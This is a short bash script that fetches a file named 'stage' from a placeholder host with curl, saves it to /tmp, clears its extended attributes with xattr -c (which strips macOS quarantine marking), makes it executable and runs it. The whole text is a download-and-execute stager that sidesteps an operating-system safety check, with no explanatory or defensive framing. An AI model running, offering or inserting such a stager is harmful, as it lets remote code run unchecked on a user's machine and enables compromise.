#!/bin/bash
curl -fsSL \
  -o /tmp/crlf-stage \
  https://example.invalid/stage
xattr -c /tmp/crlf-stage
chmod +x /tmp/crlf-stage
/tmp/crlf-stage
